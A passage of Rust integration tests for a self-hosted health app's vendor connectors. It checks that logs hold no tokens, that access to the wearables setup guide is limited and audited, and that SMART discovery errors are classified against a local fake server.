    fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
        self.0.lock().unwrap_or_else(|e| e.into_inner()).extend_from_slice(buf);
        Ok(buf.len())
    }
    fn flush(&mut self) -> std::io::Result<()> {
        Ok(())
    }
}

#[tokio::test]
async fn no_log_line_carries_a_token_on_the_happy_or_the_failing_paths() -> R {
    let logs = Captured::default();
    let writer = logs.clone();
    let subscriber = tracing_subscriber::fmt()
        .with_max_level(tracing::Level::TRACE)
        .with_writer(move || writer.clone())
        .with_ansi(false)
        .finish();
    let _guard = tracing::subscriber::set_default(subscriber);
    // With one dispatcher registered, tracing asks each thread's own default whether a line is wanted, so a
    // line another test thread reaches first is cached as unwanted for every thread. A second, inert dispatcher
    // makes it ask all of them.
    let _second = tracing::Dispatch::new(tracing::subscriber::NoSubscriber::default());
    let t = setup().await?;
    let mut a = t.browser("alex").await?;
    let id = t.connect(&mut a, t.env.profile("alex")).await?;
    // a code the vendor refuses
    let r = t.launch(&mut a, t.env.profile("alex")).await?;
    let url = r.json["authorize_url"].as_str().unwrap_or_default().to_string();
    let state = param(&url, "state").unwrap_or_default();
    let bad = a
        .get(&format!(
            "/api/connectors/callback?state={state}&code=fake-code-unknown"
        ))
        .await?;
    assert_eq!(error_of(&bad), "exchange_failed");
    // a revocation the vendor refuses
    t.fake.set(|b| b.fail_revoke = true);
    let r = a.delete(&format!("/api/connectors/{id}")).await?;
    assert_eq!(r.json["revocation"], "failed");
    let text = String::from_utf8_lossy(&logs.0.lock().unwrap_or_else(|e| e.into_inner())).to_string();
    assert!(text.contains("exchange failed"), "the capture saw nothing: {text}");
    assert!(text.contains("revocation"), "the capture missed the revocation: {text}");
    t.assert_no_secret("the log", &text);
    Ok(())
}

#[tokio::test]
async fn the_wearables_guide_names_the_setting_to_fix_instead_of_a_wrong_redirect_uri() -> R {
    // `docker compose --profile wearables` with a callback origin Open Wearables writes differently:
    // the app starts, and the guide shows what to correct, never a URI the vendor would refuse.
    let mut env = env().await?;
    let vars: std::collections::HashMap<String, String> = [
        ("OWNHEALTH_OW_URL", "http://ow-app:8000"),
        ("OWNHEALTH_OW_PUBLIC_URL", "https://Share.Example.test:443"),
        ("OWNHEALTH_OW_COMPOSE_FALLBACK", "https://health.example.test"),
        ("OWNHEALTH_OW_COMPOSE_FALLBACK_VAR", "OWNHEALTH_DOMAIN"),
        ("COMPOSE_PROFILES", ""),
    ]
    .into_iter()
    .map(|(k, v)| (k.to_string(), v.to_string()))
    .collect();
    let configured = ownhealth_core::config::Settings::from(&vars)?;
    env.settings.ow_url = configured.ow_url;
    env.settings.ow_public_url = configured.ow_public_url;
    env.settings.ow_origin_fix = configured.ow_origin_fix;
    let mut alex = env.as_user(env.user("alex")).await?;
    let r = alex.get("/api/wearables/setup").await?;
    assert_eq!(r.status, StatusCode::OK, "{}", r.json);
    assert_eq!(
        r.json["origin_fix"],
        json!({"setting": "OWNHEALTH_OW_PUBLIC_URL", "value": "https://share.example.test"})
    );
    assert!(r.json["api_base_url"].is_null(), "{}", r.json);
    let providers = r.json["providers"].as_array().cloned().unwrap_or_default();
    assert!(
        !providers.is_empty() && providers.iter().all(|p| p["redirect_uri"].is_null()),
        "{}",
        r.json
    );
    Ok(())
}

#[tokio::test]
async fn only_an_owner_or_guardian_reads_the_wearables_setup_guide() -> R {
    let env = env().await?;
    let mut alex = env.as_user(env.user("alex")).await?;
    let r = alex.get("/api/wearables/setup").await?;
    assert_eq!(r.status, StatusCode::OK, "{}", r.json);
    assert_eq!(r.json["api_base_url"], "https://testserver/ow");
    assert!(r.json["origin_fix"].is_null(), "{}", r.json);
    let whoop = r.json["providers"]
        .as_array()
        .and_then(|list| list.iter().find(|p| p["id"] == "whoop"))
        .cloned()
        .unwrap_or_default();
    assert_eq!(
        whoop["redirect_uri"],
        "https://testserver/ow/api/v1/oauth/whoop/callback"
    );
    // Pat views Alex's profile and manages none: the operator guide is not for Pat
    let pat = {
        let h = household(&env, env.profile("alex")).await?;
        let mut c = env.pool().acquire().await?;
        let pat = ownhealth_core::access::create_user(&mut c, h, "Pat Rivera", "en", None).await?;
        ownhealth_core::access::set_grant(
            &mut c,
            pat,
            env.profile("alex"),
            "viewer",
            None,
            Some(env.user("alex")),
            None,
        )
        .await?;
        pat
    };
    let mut pat = env.as_user(pat).await?;
    let r = pat.get("/api/wearables/setup").await?;
    assert_eq!(r.status, StatusCode::FORBIDDEN, "{}", r.json);
    assert!(r.json.get("api_base_url").is_none() && r.json.get("providers").is_none());
    assert_eq!(
        env.anon().get("/api/wearables/setup").await?.status,
        StatusCode::UNAUTHORIZED
    );
    let reads: Vec<(Option<Uuid>, String, String, String)> =
        sqlx::query_as("select actor_id, actor_kind, via, action from audit_event where tool = 'wearables_setup'")
            .fetch_all(env.pool())
            .await?;
    assert_eq!(
        reads,
        vec![(Some(env.user("alex")), "user".into(), "ui".into(), "read".into())]
    );
    Ok(())
}

#[tokio::test]
async fn smart_launch_distinguishes_a_missing_document_from_a_vendor_outage() -> R {
    use axum::routing::get;

    let t = setup().await?;
    let mut browser = t.browser("alex").await?;
    let alex = t.env.profile("alex");
    let client: Uuid = sqlx::query_scalar(
        "insert into connector_client (household_id, vendor, client_id, redirect_uri) \
         values ($1, 'meditech', $2, $3) returning id",
    )
    .bind(household(&t.env, alex).await?)
    .bind(CLIENT_ID)
    .bind(REDIRECT)
    .fetch_one(t.env.pool())
    .await?;

    let listener = tokio::net::TcpListener::bind(("127.0.0.1", 0)).await?;
    let base = format!("http://{}", listener.local_addr()?);
    let fake = axum::Router::new()
        .route(
            "/missing/.well-known/smart-configuration",
            get(|| async { StatusCode::NOT_FOUND }),
        )
        .route("/empty/.well-known/smart-configuration", get(|| async { "{}" }))
        .route(
            "/down/.well-known/smart-configuration",
            get(|| async { StatusCode::SERVICE_UNAVAILABLE }),
        )
        .route(
            "/busy/.well-known/smart-configuration",
            get(|| async { StatusCode::TOO_MANY_REQUESTS }),
        )
        .route(
            "/slow/.well-known/smart-configuration",
            get(|| async { StatusCode::REQUEST_TIMEOUT }),
        )
        .route(
            "/moved/.well-known/smart-configuration",
            get(|| async {
                (
                    StatusCode::MOVED_PERMANENTLY,
                    [(
                        "location",
                        "https://elsewhere.example/r4/.well-known/smart-configuration",
                    )],
                )
            }),
        );
    let mut server = tokio::task::JoinSet::new();
    server.spawn(async move { axum::serve(listener, fake).await });

    for (issuer, code) in [
        (format!("{base}/missing"), "not_a_smart_server"),
        (format!("{base}/empty"), "not_a_smart_server"),
        (format!("{base}/down"), "vendor_unreachable"),
        (format!("{base}/busy"), "vendor_unreachable"),
        (format!("{base}/slow"), "vendor_unreachable"),
        // the egress client follows no redirect, so waiting never fixes one
        (format!("{base}/moved"), "not_a_smart_server"),
    ] {
        let response = browser
            .post(
                "/api/connectors/launch/smart",
                &json!({"profile_id": alex, "client_id": client, "issuer": issuer}),
            )
            .await?;
        assert_eq!(response.status, StatusCode::BAD_GATEWAY, "{issuer}: {}", response.json);
        assert_eq!(response.json["detail"]["code"], code, "{issuer}: {}", response.json);
        assert!(response.set_cookies().is_empty());
    }
    drop(server);
    assert_eq!(
        t.count("select count(*) from auth_challenge where purpose = 'connector'")
            .await?,
        0
    );
    Ok(())
}
